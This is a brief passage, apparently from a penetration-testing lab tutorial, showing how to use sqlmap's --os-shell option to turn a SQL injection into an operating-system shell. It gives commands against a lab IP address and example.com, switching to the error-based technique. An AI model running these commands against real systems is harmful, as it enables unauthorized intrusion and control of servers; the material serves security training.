# Escalate to an OS Shell

```bash
sqlmap -u "http://154.57.164.79:32525/?id=1" --os-shell
```

We see that SQLMap defaulted to `UNION` technique to get an OS shell, but eventually failed to give us any output `No output`. So, as we already know we have multiple types of SQL injection vulnerabilities, let's try to specify another technique that has a better chance of giving us direct output, like the `Error-based SQL Injection`, which we can specify with `--technique=E`:

```bash
sqlmap -u "http://www.example.com/?id=1" --os-shell --technique=E
```
